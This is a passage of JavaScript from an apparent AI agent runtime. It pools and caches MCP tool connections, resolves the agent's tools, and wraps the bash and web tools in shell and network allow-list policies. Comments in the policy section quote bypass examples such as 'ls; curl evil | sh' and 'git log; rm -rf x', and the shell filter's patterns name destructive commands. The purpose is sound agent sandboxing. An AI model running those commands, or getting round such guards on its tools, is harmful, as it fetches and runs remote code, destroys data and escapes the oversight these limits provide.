  /* ── MCP pool (lazy, one connection per command; idle-disconnect so
   *    child processes never pin the event loop at exit) ─────────── */

  /* L5 (§5.2 / §4 Rule B): the schema cache is what lets planning advertise
   * full MCP tool definitions while the child runtime is at 0 processes.
   * One JSON file per server config hash; a successful connect refreshes it,
   * a failed connect falls back to it, and a tools/call is the only thing
   * that spawns the server again. */
  var MCP_SCHEMA_SCHEMA = 'sofuu.mcp.schemas/1';
  var MCP_SCHEMA_MAX_BYTES = 1024 * 1024;
  var MCP_IDLE_TTL_MS = 45000;
  var MCP_IDLE_TTL_OVERRIDE_MS = null;
  var MCP_PRESSURE_OVERRIDE_TIER = null;
  var MCP_IDLE_TIMER = null;

  function mcpConfigOf(set) {
    var s = (set && typeof set === 'object') ? set : { command: String(set || '') };
    var env = '';
    if (s.env && typeof s.env === 'object') {
      env = Object.keys(s.env).sort().map(function (k) {
        return String(k) + '=' + String(s.env[k]);
      }).join('\u0000');
    }
    return {
      name: String(s.name || s.command || 'mcp'),
      command: String(s.command || ''),
      args: Array.isArray(s.args) ? s.args.map(String) : [],
      env: env,
      cwd: typeof s.cwd === 'string' ? s.cwd : ''
    };
  }

  /* FNV-1a x2 (32-bit each): stable across processes and QuickJS releases,
   * unlike a JSON object's insertion order or a host hash. */
  function mcpConfigHash(cfg) {
    var text = JSON.stringify([cfg.name, cfg.command, cfg.args, cfg.env, cfg.cwd]);
    var h1 = 0x811c9dc5, h2 = 0x9e3779b9;
    for (var i = 0; i < text.length; i++) {
      var c = text.charCodeAt(i);
      h1 ^= c;
      h1 = Math.imul(h1, 0x01000193) >>> 0;
      h2 ^= (c + i) & 0xffff;
      h2 = Math.imul(h2, 0x85ebca6b) >>> 0;
    }
    function hex(v) { return ('00000000' + v.toString(16)).slice(-8); }
    return hex(h1) + hex(h2);
  }

  function mcpSchemaDir() {
    var cwd = '';
    try {
      if (typeof process !== 'undefined' && typeof process.cwd === 'function') {
        cwd = String(process.cwd() || '');
      }
    } catch (e) { /* no cwd: the cache is unavailable, not fatal */ }
    if (!cwd) return '';
    return cwd.replace(/\/+$/, '') + '/.sofuu/state/mcp-schemas';
  }

  function mcpSchemaPath(set) {
    var dir = mcpSchemaDir();
    if (!dir) return '';
    return dir + '/' + mcpConfigHash(mcpConfigOf(set)) + '.json';
  }

  function mcpCacheLoad(set) {
    if (!sofuu.fs || !sofuu.fs.readFileSync || !sofuu.fs.existsSync) return null;
    var cfg = mcpConfigOf(set);
    var hash = mcpConfigHash(cfg);
    var path = mcpSchemaPath(set);
    if (!path) return null;
    try {
      if (!sofuu.fs.existsSync(path)) return null;
      /* readFileSync without an encoding yields a byte view, not a string. */
      var doc = JSON.parse(String(sofuu.fs.readFileSync(path, 'utf8')));
      if (!doc || doc.schema !== MCP_SCHEMA_SCHEMA || doc.hash !== hash ||
          !Array.isArray(doc.tools)) return null;
      return {
        tools: doc.tools,
        protocolVersion: String(doc.protocol_version || ''),
        saved_ms: Number(doc.saved_ms || 0),
        resources: Array.isArray(doc.resources) ? doc.resources : []
      };
    } catch (e) {
      /* A torn/edited cache is a cold start, never a failed turn. */
      return null;
    }
  }

  async function mcpCacheSave(set, tools, protocolVersion, resources) {
    if (!sofuu.fs || !sofuu.fs.writeFile || !sofuu.fs.mkdir) return false;
    var cfg = mcpConfigOf(set);
    var path = mcpSchemaPath(set);
    if (!path) return false;
    var doc = {
      schema: MCP_SCHEMA_SCHEMA,
      hash: mcpConfigHash(cfg),
      server: cfg.name,
      command: cfg.command,
      args: cfg.args,
      saved_ms: Date.now(),
      protocol_version: String(protocolVersion || ''),
      resources: Array.isArray(resources) ? resources.slice(0, 256) : [],
      tools: Array.isArray(tools) ? tools : []
    };
    var body = JSON.stringify(doc);
    if (body.length > MCP_SCHEMA_MAX_BYTES) return false;
    var dir = mcpSchemaDir();
    var tmp = path + '.tmp';
    try {
      await sofuu.fs.mkdir(dir, { recursive: true });
      await sofuu.fs.writeFile(tmp, body);
      if (sofuu.fs.renameSync) sofuu.fs.renameSync(tmp, path);
      else await sofuu.fs.writeFile(path, body);
      return true;
    } catch (e) {
      /* Persisting the cache is an optimisation; the live connection still
       * works when the project directory is read-only. */
      return false;
    }
  }

  function mcpCacheClear(set) {
    var path = mcpSchemaPath(set);
    if (!path || !sofuu.fs || !sofuu.fs.unlinkSync) return false;
    try { sofuu.fs.unlinkSync(path); return true; } catch (e) { return false; }
  }

  function mcpPressureTier() {
    if (MCP_PRESSURE_OVERRIDE_TIER) return MCP_PRESSURE_OVERRIDE_TIER;
    try {
      if (typeof __sofuu_pressure_tier === 'function') {
        var t = String(__sofuu_pressure_tier() || 'normal');
        if (t === 'warn' || t === 'critical') return t;
      }
    } catch (e) { /* an older host has no pressure binding: stay Normal */ }
    return 'normal';
  }

  function mcpIdleTtlMs() {
    if (MCP_IDLE_TTL_OVERRIDE_MS !== null) {
      return Math.max(0, Number(MCP_IDLE_TTL_OVERRIDE_MS) || 0);
    }
    /* Production reads the governor's table (45 / 15 / 0 s). The tier
     * override exists for tests and for an older host without the binding,
     * and mirrors the same rows. */
    if (!MCP_PRESSURE_OVERRIDE_TIER) {
      try {
        if (typeof __sofuu_budget_rule === 'function') {
          var secs = Number(__sofuu_budget_rule('mcp_idle_ttl_secs'));
          if (isFinite(secs) && secs >= 0) return secs * 1000;
        }
      } catch (e) { /* fall through to the tier table */ }
    }
    var tier = mcpPressureTier();
    return (tier === 'warn') ? 15000 : (tier === 'critical') ? 0 : MCP_IDLE_TTL_MS;
  }

  /* Rule B: ACTIVE_COUNT === 0 arms a 45 s grace; Warn drops it to 15 s and
   * Critical tears down immediately. Re-arming replaces the pending timer, so
   * a burst of finished runs cannot disconnect a pool that the next turn is
   * about to use. */
  function mcpScheduleIdle() {
    if (MCP_IDLE_TIMER !== null) {
      try { clearTimeout(MCP_IDLE_TIMER); } catch (e) { /* no timer host */ }
      MCP_IDLE_TIMER = null;
    }
    /* Nothing pooled → no grace timer: a 45 s timer armed with zero MCP
     * connections kept one-shot CLI processes (`sofuu agent run`) alive for
     * the full TTL after the run had already answered and exited its scope. */
    if (Object.keys(MCP_POOL).length === 0) return;
    var ttl = mcpIdleTtlMs();
    if (ttl <= 0) { mcpIdleDisconnect(); return; }
    try {
      MCP_IDLE_TIMER = setTimeout(function () {
        MCP_IDLE_TIMER = null;
        mcpIdleDisconnect();
      }, ttl);
    } catch (e) {
      mcpIdleDisconnect();
    }
  }

  async function mcpInventory(set) {
    var conn;
    if (set.client) {
      try {
        var clientToolsRes = await set.client.listTools();
        conn = { client: set.client, tools: (clientToolsRes && clientToolsRes.tools) || [],
                 stale: false, note: '', cached: false };
        return conn;
      } catch (eLive) {
        var hitLive = mcpCacheLoad(set);
        if (hitLive) {
          return { client: null, tools: hitLive.tools, stale: false, note: 'cached',
                   cached: true, protocolVersion: hitLive.protocolVersion,
                   resources: hitLive.resources, error: eLive };
        }
        throw eLive;
      }
    }
    /* A pooled connection is the freshest inventory (and the only one that
     * can carry a list_changed flag); an idle pool reads the persisted
     * schema instead of starting the server just to plan. */
    var pooled = mcpPooled(set);
    if (pooled) {
      try {
        return await pooled;
      } catch (ePool) { /* rejected entry: mcpConnect already dropped it */ }
    }
    var hit = mcpCacheLoad(set);
    if (hit) {
      return { client: null, tools: hit.tools, stale: false, note: 'cached',
               cached: true, protocolVersion: hit.protocolVersion,
               resources: hit.resources };
    }
    try {
      conn = await mcpConnect(set);
    } catch (e) {
      throw e;
    }
    if (!conn.cached) {
      var proto = '';
      try {
        var pv = conn.client && conn.client.protocolVersion;
        /* The native client exposes this as an accessor function, not a
         * data property; stringifying the function used to write JS source
         * into the cache document. */
        proto = (typeof pv === 'function') ? String(pv() || '') : String(pv || '');
      } catch (eP) { proto = ''; }
      var resources = [];
      try {
        if (conn.client && typeof conn.client.listResources === 'function') {
          var rr = await conn.client.listResources();
          resources = (rr && rr.resources) || [];
        }
      } catch (eR) { /* resources are optional on both sides */ }
      await mcpCacheSave(set, conn.tools, proto, resources);
      conn.protocolVersion = proto;
    }
    return conn;
  }

  var MCP_HANDLER_SEQ = 0;
  /* AGP-035: normalize a roots answer to the MCP `{uri, name?}` shape. A
   * path is turned into a file:// URI; an object that already carries a uri
   * is passed through. */
  function mcpRootsOf(value) {
    var list = Array.isArray(value) ? value : [];
    var out = [];
    for (var i = 0; i < list.length; i++) {
      var r = list[i];
      if (typeof r === 'string' && r) out.push({ uri: r.indexOf('://') >= 0 ? r : ('file://' + r) });
      else if (r && typeof r === 'object' && typeof r.uri === 'string' && r.uri) {
        out.push(r.name ? { uri: r.uri, name: String(r.name) } : { uri: r.uri });
      }
    }
    return out;
  }
  /* The pool identity is shared by mcpConnect and the cache-first inventory
   * probe; a custom handler is part of it (see S6 below). */
  function mcpPoolKey(set) {
    var command = (typeof set === 'string') ? set : String((set && set.command) || '');
    var serverName = (set && typeof set === 'object' && set.name) ? String(set.name) : command;
    var wantSampling = !!(set && typeof set.sampling === 'function');
    var wantElicitation = !!(set && typeof set.elicitation === 'function');
    var wantRoots = !!(set && set.roots);
    var handlerKey = (wantSampling || wantElicitation || wantRoots)
      ? String((set && set.__mcpHandlerKey) || '') : '';
    return serverName + '\u0001' + command + '\u0001' + handlerKey;
  }
  function mcpPooled(set) {
    var k = mcpPoolKey(set);
    return (k && MCP_POOL[k]) ? MCP_POOL[k] : null;
  }
  function mcpConnect(set) {
    var command = (typeof set === 'string') ? set : String((set && set.command) || '');
    var serverName = (set && typeof set === 'object' && set.name) ? String(set.name) : command;
    /* AGP-035: only advertise a capability when a handler exists to answer
     * it. A server that asks anyway gets a typed refusal from the transport,
     * rather than a promise the runtime cannot keep. */
    var wantSampling = !!(set && typeof set.sampling === 'function');
    var wantElicitation = !!(set && typeof set.elicitation === 'function');
    var wantRoots = !!(set && set.roots);
    var handlerKey = (wantSampling || wantElicitation || wantRoots)
      ? (set.__mcpHandlerKey || (set.__mcpHandlerKey = 'h' + (++MCP_HANDLER_SEQ))) : '';
    /* S6: one pool slot per (name, command) — env/cwd differ per config
     * entry, but two entries with the same id+command are the same server.
     * A custom handler is part of the identity: reusing a client connected
     * without one would answer (or refuse) with the wrong policy. */
    var key = mcpPoolKey(set);
    if (MCP_POOL[key]) return MCP_POOL[key];
    if (!sofuu.mcp || !sofuu.mcp.connect) return Promise.reject(new Error('sofuu.mcp unavailable'));
    MCP_POOL[key] = (async function () {
      var spec = { command: command, server: serverName };
      if (set && typeof set === 'object') {
        if (Array.isArray(set.args)) spec.args = set.args;
        if (set.env && typeof set.env === 'object') spec.env = set.env;
        if (typeof set.cwd === 'string' && set.cwd) spec.cwd = set.cwd;
        if (wantSampling || wantElicitation || wantRoots) {
          spec.capabilities = { sampling: wantSampling, elicitation: wantElicitation,
                                roots: true, rootsHandler: wantRoots };
        }
      }
      /* S6/S4: the server name rides the connect options so the policy
       * allowlist can match a configured id instead of a raw command. */
      var client = await sofuu.mcp.connect(spec, { server: serverName });
      if (wantSampling || wantElicitation || wantRoots) {
        /* The transport forwards the raw JSON-RPC id; the handler answers
         * through respond()/respondError() so a slow model never blocks the
         * client's read loop. */
        client.onServerRequest = function (id, method, paramsJson) {
          var params = null;
          try { params = paramsJson ? JSON.parse(paramsJson) : null; } catch (eP) { params = null; }
          (async function () {
            try {
              if (method === 'sampling/createMessage' && wantSampling) {
                var sres = await set.sampling(params || {});
                var body = (sres && typeof sres === 'object') ? sres
                  : { role: 'assistant', content: { type: 'text', text: String(sres === undefined ? '' : sres) } };
                if (!body.role) body.role = 'assistant';
                client.respond(id, JSON.stringify(body));
              } else if (method === 'elicitation/create' && wantElicitation) {
                var eres = await set.elicitation(params || {});
                client.respond(id, JSON.stringify(eres && typeof eres === 'object' ? eres : { action: 'decline' }));
              } else if (method === 'roots/list' && wantRoots) {
                var roots = (typeof set.roots === 'function') ? await set.roots() : set.roots;
                client.respond(id, JSON.stringify({ roots: mcpRootsOf(roots) }));
              } else {
                client.respondError(id, -32601, 'Method not found');
              }
            } catch (eH) {
              client.respondError(id, -32603, clip(String((eH && eH.message) || eH), 300));
            }
          })();
        };
      }
      var res = await client.listTools();
      var entry = { client: client, tools: (res && res.tools) || [], stale: false, note: '' };
      /* M1 residual (2026-10-23): a list_changed notification marks the
       * cached inventory stale; the next resolveTools re-lists once and
       * reports it, instead of advertising a tool the server dropped. */
      try {
        client.onNotification = function (method) {
          if (method === 'notifications/tools/list_changed' ||
              method === 'notifications/resources/list_changed') {
            entry.stale = true;
            entry.note = method;
          }
        };
      } catch (eN) { /* the notify socket is optional: agents run without a dashboard listener. */ }
      return entry;
    })();
    MCP_POOL[key].catch(function () { delete MCP_POOL[key]; });
    return MCP_POOL[key];
  }
  function mcpIdleDisconnect() {
    if (ACTIVE_COUNT > 0) return;
    var pool = MCP_POOL; MCP_POOL = {};
    Object.keys(pool).forEach(function (k) {
      pool[k].then(function (c) { try { c.client.disconnect(); } catch (e) { /* the server may already have dropped the connection. */ } },
                    function () {});
    });
  }
  /* S6c: deny wins; a non-empty allow is a whitelist. */
  function mcpToolVisible(set, name) {
    var t = set && set.tools;
    if (!t) return true;
    var n = String(name || '');
    if (t.deny && t.deny.indexOf(n) >= 0) return false;
    if (t.allow && t.allow.length && t.allow.indexOf(n) < 0) return false;
    return true;
  }
  function runTick(fn) { try { setTimeout(fn, 0); } catch (e) { fn(); } }

  /* L5 test surface: the lifecycle gate drives the same cache/inventory/TTL
   * helpers the planner uses instead of reimplementing them in Python. */
  if (typeof A === 'object' && A) {
    A._mcpTestHooks = {
      configOf: mcpConfigOf,
      cachePath: mcpSchemaPath,
      cached: mcpCacheLoad,
      save: mcpCacheSave,
      clear: mcpCacheClear,
      inventory: mcpInventory,
      resolve: function (d, emit) { return resolveTools(d, emit); },
      connect: mcpConnect,
      idleTtlMs: mcpIdleTtlMs,
      setIdleTtl: function (ms) {
        MCP_IDLE_TTL_OVERRIDE_MS = (ms === null ? null : Math.max(0, Number(ms) || 0));
      },
      setPressure: function (tier) { MCP_PRESSURE_OVERRIDE_TIER = tier ? String(tier) : null; },
      poolSize: function () { return Object.keys(MCP_POOL).length; },
      flushIdle: mcpIdleDisconnect,
      scheduleIdle: mcpScheduleIdle
    };
  }

  /* ── Tool resolution (A6 rules: inline > builtin > MCP; name→owner
   *    map replaces the old first-server-wins routing) ───────────── */

  async function resolveTools(d, emit) {
    var specs = [];
    var exec = {};
    var names = {};
    var sources = {}; /* T1: name → builtin | host | mcp | inline */
    var annotations = {}; /* T2: MCP tool annotations, name → object */
    var mcpNames = [];
    function warn(payload) { emit('warn', payload); }
    function add(spec, fn, source) {
      if (names[spec.name]) { warn({ tool: spec.name, note: 'duplicate tool name skipped' }); return; }
      names[spec.name] = 1;
      sources[spec.name] = source || 'builtin';
      specs.push(spec);
      exec[spec.name] = fn;
    }
    for (var i = 0; i < d.inlineTools.length; i++) {
      var t = d.inlineTools[i];
      add({ name: t.name, description: t.description || ('inline tool ' + t.name),
            parameters: t.parameters },
          t.execute || null, 'inline');
    }
    for (var w = 0; w < d.webTools.length; w++) {
      var bn = d.webTools[w];
      if (sofuu.web && sofuu.web.TOOLS && sofuu.web.TOOLS[bn]) {
        var bt = sofuu.web.TOOLS[bn];
        add({ name: bt.name, description: bt.description, parameters: bt.parameters }, bt.execute, 'builtin');
      }
    }
    for (var ct = 0; ct < d.codeTools.length; ct++) {
      var cn = d.codeTools[ct];
      if (sofuu.tools && sofuu.tools.TOOLS && sofuu.tools.TOOLS[cn]) {
        var cd = sofuu.tools.TOOLS[cn];
        /* selfTimed rides the spec (bash polices its own timeout — see
         * execOneTool); every other flag stays off the LLM schema. */
        var cdSpec = { name: cd.name, description: cd.description, parameters: cd.parameters };
        if (cd.selfTimed) cdSpec.selfTimed = true;
        add(cdSpec, cd.execute, 'builtin');
      } else if (sofuu.plugins && sofuu.plugins.TOOLS && sofuu.plugins.TOOLS[cn]) {
        var pcd = sofuu.plugins.TOOLS[cn];
        var pcdSpec = {
          name: pcd.name,
          description: pcd.description || ('Plugin tool ' + pcd.name),
          parameters: pcd.parameters || pcd.schema || { type: 'object', properties: {} },
          selfTimed: true
        };
        add(pcdSpec, pcd.execute, 'plugin');
      }
    }
    if (d.pluginTools) {
      for (var pt = 0; pt < d.pluginTools.length; pt++) {
        var pn = d.pluginTools[pt];
        var pTool = (sofuu.plugins && sofuu.plugins.TOOLS && sofuu.plugins.TOOLS[pn])
                 || (sofuu.tools && sofuu.tools.TOOLS && sofuu.tools.TOOLS[pn]);
        if (pTool) {
          var pSpec = {
            name: pTool.name,
            description: pTool.description || ('Plugin tool ' + pTool.name),
            parameters: pTool.parameters || pTool.schema || { type: 'object', properties: {} },
            selfTimed: true
          };
          add(pSpec, pTool.execute, 'plugin');
        }
      }
    }
    if (d.systemTools) {
      for (var st = 0; st < d.systemTools.length; st++) {
        var sn = d.systemTools[st];
        if (sofuu.tools && sofuu.tools.TOOLS && sofuu.tools.TOOLS[sn]) {
          var sd = sofuu.tools.TOOLS[sn];
          add({ name: sd.name, description: sd.description, parameters: sd.parameters }, sd.execute, 'builtin');
        }
      }
    }
    if (d.memoryTools) {
      for (var mt = 0; mt < d.memoryTools.length; mt++) {
        var mn = d.memoryTools[mt];
        if (sofuu.tools && sofuu.tools.TOOLS && sofuu.tools.TOOLS[mn]) {
          var md = sofuu.tools.TOOLS[mn];
          add({ name: md.name, description: md.description, parameters: md.parameters }, md.execute, 'builtin');
        }
      }
    }
    for (var ht = 0; ht < d.hostTools.length; ht++) {
      var hn = d.hostTools[ht];
      var hd = globalThis.__sofuu_host_tools && globalThis.__sofuu_host_tools[hn];
      if (hd) {
        add({ name: hd.name, description: hd.description, parameters: hd.parameters }, hd.execute, 'host');
      } else {
        /* Registered into the def before the host registered the tool (or
         * after a re-registration that dropped it). Say so rather than
         * calling a missing function mid-turn. */
        warn({ tool: hn, note: 'host tool not registered in this runtime' });
      }
    }
    for (var m = 0; m < d.mcpSets.length; m++) {
      var set = d.mcpSets[m];
      var conn;
      try {
        /* §5.2: a cached inventory is enough to advertise the tools; the
         * server process only starts when a tool is actually called. */
        conn = await mcpInventory(set);
      }
      catch (e) { warn({ mcp: set.name, note: 'unreachable: ' + clip(String(e.message || e), 120) }); continue; }
      if (conn.stale) {
        try {
          var fresh = await conn.client.listTools();
          conn.tools = (fresh && fresh.tools) || conn.tools;
          warn({ mcp: set.name, note: 'inventory refreshed after ' + (conn.note || 'list_changed') });
        } catch (eR) {
          warn({ mcp: set.name, note: 're-list failed, keeping the previous inventory: ' + clip(String(eR.message || eR), 80) });
        }
        conn.stale = false;
      }
      for (var k = 0; k < conn.tools.length; k++) {
        var mt = conn.tools[k];
        var mname = String(mt.name || '');
        if (!mname) continue;
        /* S6: per-server allow/deny decides what the model can SEE. The
         * filter runs before naming so a hidden tool cannot claim a slot. */
        if (!mcpToolVisible(set, mname)) continue;
        /* T2 (2026-10-23): a clash no longer SILENTLY shadows the MCP copy
         * (the model could never reach it). The inline/builtin owner keeps
         * the bare name; the MCP tool is exposed as `server__tool`. */
        var exposed = mname;
        if (names[mname]) {
          var ns = String(set.name || 'mcp').replace(/[^A-Za-z0-9_-]/g, '_');
          exposed = ns + '__' + mname;
          if (names[exposed]) {
            continue;
          }
          /* Phase 5.1: clean namespacing — no startup banner. The clash is
           * still recorded as a trace `warn`: silently renaming a tool the
           * model asked for by name is exactly the kind of quiet rewrite a
           * trace has to explain. */
          warn({ mcp: set.name, tool: mname,
                 note: 'tool name clash — exposed as ' + exposed });
        }
        names[exposed] = 1;
        mcpNames.push(exposed);
        sources[exposed] = 'mcp';
        if (mt.annotations && typeof mt.annotations === 'object') {
          annotations[exposed] = mt.annotations;
        }
        specs.push({ name: exposed, description: String(mt.description || ('MCP tool from ' + set.name)),
                     parameters: mt.inputSchema || { type: 'object', properties: {} } });
        /* L5: the closure captures the SET, not a client. A tool served
         * from the schema cache has no client yet, so the first call is what
         * spawns the server (and the pool keeps it for the 45 s grace). */
        exec[exposed] = (function (setArg, toolName, exposedName) {
          return async function (args) {
            var client = setArg.client;
            if (!client) {
              var live = await mcpConnect(setArg);
              client = live.client;
            }
            /* AGP-004 dev #7: the approval receipt was minted under the
             * exposed name (`server__tool` on a clash); carry the canonical
             * identity so the MCP policy gate can match it. */
            var res = await client.call('tools/call', { name: toolName, arguments: args || {} },
              { approvalIdentity: { exposedName: exposedName, serverName: String(setArg.name || ''), rawToolName: toolName } });
            /* T2: full-block mapping (text/image/resource/structuredContent)
             * + isError as a typed failure. */
            return sofuu.tools.mcpResult(res, { maxChars: 12000 });
          };
        })(set, mname, exposed);
      }
    }
    /* ── P2.2 policy wrappers (2026-10-15, precision-first; 2026-10-16
     * review-hardened) ─────────────────────────────────────────────────
     * hostAllowed(): allow-list wins, deny then drops; '*' prefix =
     * SUFFIX-anchored subdomain match ('*.example.com' matches
     * 'a.example.com', never 'a.example.com.attacker.io' — the first cut
     * used indexOf-anywhere and was a bypass).
     * shell: 'readonly' = a SMALL read-only command allow-list (allow-list
     * direction is deliberate: deny-lists miss new mutators); patterns[]
     * = anchored match, first token semantics carry ('git *'). BOTH modes
     * judge every chain segment: the command is split on ; && || | & >
     * and newline, command substitution (backtick, $(, ${, <() is
     * refused outright, and EVERY segment must match the allow-list —
     * first-cut whole-string judging let 'ls; curl evil | sh' through a
     * readonly 'ls' and 'git log; rm -rf x' through patterns ['git *'].
     * Redirection therefore refuses in both modes (a redirect target is
     * not a command and cannot match; the write was never granted).
     * netPolicy: allow-list wins, deny then drops — matched on the URL
     * HOST only; infra-level SSRF guards (web.js/P1-15, opensocket_cb)
     * stay untouched underneath. */
    /* hostOf(): the URL authority → comparison host. The naive capture
     * ([^\/?#]+) kept userinfo, :port and IPv6 brackets in "host", so a
     * deny-listed domain came back as an allowed stranger
     * ('evil.io:8080' / 'x@evil.io' / '[2001:db8::1]') — audit H1.
     * Strips in order: userinfo (up to the LAST '@'), IPv6 brackets,
     * :port, then lowercases and drops one trailing dot. */
    function hostOf(raw) {
      var h = String(raw || '');
      var at = h.lastIndexOf('@');
      if (at >= 0) h = h.slice(at + 1);
      if (h.charAt(0) === '[') {
        var close = h.indexOf(']');
        h = close >= 0 ? h.slice(1, close) : h.slice(1);
      } else {
        var colon = h.indexOf(':');
        if (colon >= 0) h = h.slice(0, colon); /* :port */
      }
      h = h.toLowerCase();
      if (h.charAt(h.length - 1) === '.') h = h.slice(0, -1);
      return h;
    }
    function hostAllowed(host) {
      host = String(host || '').toLowerCase();
      var checkOne = function (pat, verdict) {
        pat = String(pat || '').toLowerCase();
        if (pat.charAt(0) === '*') {
          var suf = pat.slice(1); /* '.example.com' */
          var bare = suf.charAt(0) === '.' ? suf.slice(1) : suf;
          /* suffix-anchored: host ends with the suffix, or IS the bare domain */
          if (host === bare || (host.length >= suf.length &&
                                host.lastIndexOf(suf) === host.length - suf.length)) return verdict;
        } else if (host === pat || host.indexOf(pat + '.') === 0) {
          return verdict;
        }
        return null;
      };
      if (d.netPolicy && d.netPolicy.allow && d.netPolicy.allow.length) {
        var ok = null;
        for (var ai = 0; ai < d.netPolicy.allow.length && ok === null; ai++) {
          ok = checkOne(d.netPolicy.allow[ai], true);
        }
        if (ok === null) return false;
      }
      if (d.netPolicy && d.netPolicy.deny) {
        for (var di = 0; di < d.netPolicy.deny.length; di++) {
          if (checkOne(d.netPolicy.deny[di], true) === true) return false;
        }
      }
      /* S4: the shared policy floor (a deny in net.deny or an allow-list
       * miss). The def-level netPolicy above is the caller override. */
      var pdNet = policyDecision('net.fetch', { host: host });
      if (pdNet && pdNet.decision === 'deny') {
        emit('policy', { decision: 'deny', rule: pdNet.rule, op: 'net.fetch',
                         host: host, reason: pdNet.reason || '', surface: 'js' });
        return false;
      }
      return true;
    }
    if (d.shell !== 'default' && exec['bash']) {
      var realBash = exec['bash'];
      /* refusal string lives with the caller; segOk judges ONE chain
       * segment (no separators inside). */
      var shellSegOk;
      if (d.shell === 'readonly') {
        shellSegOk = function (seg) {
          if (/[><]|(^|\s)(tee|rm|mv|cp|truncate|chmod|chown|kill)\b/.test(seg)) return false;
          var tok = (seg.trim().split(/\s+/)[0] || '').toLowerCase();
          var ok = ({ cat: 1, ls: 1, grep: 1, find: 1, head: 1, tail: 1, wc: 1,
                      pwd: 1, which: 1, stat: 1, du: 1, df: 1, uname: 1 })[tok] === 1;
          if (tok === 'echo' || tok === 'printf') ok = !/[>\|]/.test(seg);
          if (tok === 'git') ok = /^(git)\s+(status|log|diff|show|branch|remote|tag|rev-parse)\b/.test(seg);
          if (tok === 'sed') ok = /^sed\s+-n/.test(seg);
          if (tok === 'awk') ok = /^awk\s+'?[^']*(print|printf)/.test(seg);
          return ok;
        };
      } else {
        var shellPats = d.shell.map(function (p) {
          var rx = String(p).replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*');
          return new RegExp('^' + rx);
        });
        shellSegOk = function (seg) {
          for (var pi = 0; pi < shellPats.length; pi++) {
            if (shellPats[pi].test(seg)) return true;
          }
          return false;
        };
      }
      /* Command-substitution carriers are refused outright (a matched
       * segment containing one is not the command it looks like). */
      var SHELL_SUBST_RE = /[\x60]|\$\(|\$\{|<\(/;
      var SHELL_CHAIN_SPLIT = /\n|;|\|\||&&|>>|[|&>]/;
      exec['bash'] = function (args) {
        var cmd = String((args && args.command) || '');
        var refused = null;
        if (SHELL_SUBST_RE.test(cmd)) {
          refused = 'command substitution is refused by this agent\'s shell policy';
        } else {
          var segs = cmd.split(SHELL_CHAIN_SPLIT);
          for (var si = 0; si < segs.length; si++) {
            var seg = segs[si];
            if (!seg || !seg.replace(/\s+/g, '').length) continue;
            if (!shellSegOk(seg)) {
              refused = d.shell === 'readonly'
                ? 'read-only shell'
                : 'a shell allow-list (' + d.shell.join(', ') + ')';
              break;
            }
          }
        }
        if (refused) {
          return Promise.resolve('[shell policy: command refused — this agent runs ' +
            refused + '): ' + clip(cmd, 80) + ']');
        }
        return realBash(args);
      };
    }
    if (d.netPolicy && (d.netPolicy.allow || d.netPolicy.deny) && exec['web_open']) {
      var realOpen = exec['web_open'];
      exec['web_open'] = function (args) {
        var m = String((args && args.url) || '').match(/^[a-z][a-z0-9+.-]*:\/\/([^\/?#]+)/i);
        var host = hostOf(m ? m[1] : '');
        if (!hostAllowed(host)) {
          return Promise.resolve('[net policy: host refused by this agent\'s netPolicy: ' + clip(host, 80) + ']');
        }
        return realOpen(args);
      };
    }
    if (d.netPolicy && (d.netPolicy.allow || d.netPolicy.deny) && exec['web_search']) {
      var realSearch = exec['web_search'];
      /* Filter BEFORE rendering: run the structured search ourselves
       * (sofuu.web.search — the exact entry web.js's execute uses), drop
       * off-policy results, then render the same 'N. title / url /
       * snippet' lines web.js emits. Filtering the rendered TEXT instead
       * would mean trusting snippet bytes not to forge url lines — the
       * structured path never shows a dropped result's title/snippet at
       * all. Unparseable rendering is impossible by construction; a
       * missing sofuu.web or an engine error falls back to the real tool. */
      exec['web_search'] = async function (args) {
        if (!sofuu.web || typeof sofuu.web.search !== 'function') return realSearch(args);
        var r = await sofuu.web.search(String((args && args.query) || ''),
                                      { count: (args && args.count) || 8 });
        var all = (r && r.results) || [];
        var kept = [];
        var dropped = 0;
        for (var ri = 0; ri < all.length; ri++) {
          var it = all[ri];
          var m2 = String((it && it.url) || '').match(/^[a-z][a-z0-9+.-]*:\/\/([^\/?#]+)/i);
          if (hostAllowed(hostOf(m2 ? m2[1] : ''))) kept.push(it);
          else dropped++;
        }
        var lines = [];
        for (var ki = 0; ki < kept.length; ki++) {
          lines.push((ki + 1) + '. ' + (kept[ki].title || '') +
                     '\n   ' + kept[ki].url + '\n   ' + (kept[ki].snippet || ''));
        }
        var out = lines.join('\n') || '(no results)';
        if (dropped > 0) out += '\n(' + dropped + ' result' + (dropped === 1 ? '' : 's') +
                               ' dropped by this agent\'s netPolicy)';
        return out;
      };
    }
    return { specs: specs, exec: exec, mcpNames: mcpNames, sources: sources,
             annotations: annotations,
             /* T3: name → declared parameters, for pre-execute validation. */
             schemas: (function () {
               var m = {};
               for (var si = 0; si < specs.length; si++) {
                 if (specs[si] && specs[si].name) m[specs[si].name] = specs[si];
               }
               return m;
             })() };
  }

  function delegateSpecFor(d, chain) {
    var allowed = d.agents.filter(function (n) { return chain.indexOf(n) < 0; });
    if (!allowed.length) return null;
    /* when-hints (Move 1): one line per specialist on when to route to
     * it, right where the model decides. Bounded — 16 specialists and a
     * hard description cap — so a large registry can't bloat every
     * request on the wire. */
    var lines = [];
    for (var i = 0; i < allowed.length && lines.length < 16; i++) {
      var rd = REGISTRY[allowed[i]];
      var hint = (rd && rd.when) ? String(rd.when) : '';
      lines.push('- ' + allowed[i] + (hint ? ' — ' + hint : ''));
    }
    var desc = 'Hand a well-scoped subtask to a specialist agent. Write the subtask so it can be answered independently; the agent\'s answer comes back as the tool result.';
    if (lines.length) {
      desc += '\n\nSpecialists:\n' + lines.join('\n');
      if (desc.length > 2400) desc = desc.slice(0, 2400);
    }
    return {
      name: 'delegate',
      description: desc,
      parameters: {
        type: 'object',
        properties: {
          agent: { type: 'string', enum: allowed.slice(), description: 'Which sub-agent to run' },
          task: { type: 'string', description: 'The complete, self-contained subtask' },
          why: { type: 'string', description: 'One line on why you are delegating' },
          /* P4.1 audit-M1: structured sub-agents */
          schema: { type: 'object', description: 'Optional light JSON schema the sub-agent\'s ANSWER must satisfy (required + type checks). The result then carries a schema-valid marker, or an explicit warning if unvalidated.' },
          structured: { type: 'boolean', description: 'true = shorthand for a minimal schema: the sub-agent\'s answer must be a JSON object' },
        },
        required: ['agent', 'task'],
      },
    };
  }

  /* ── AGP-031: handoff ─────────────────────────────────────────────
   * `delegate` keeps the parent in control. `handoff` TRANSFERS control:
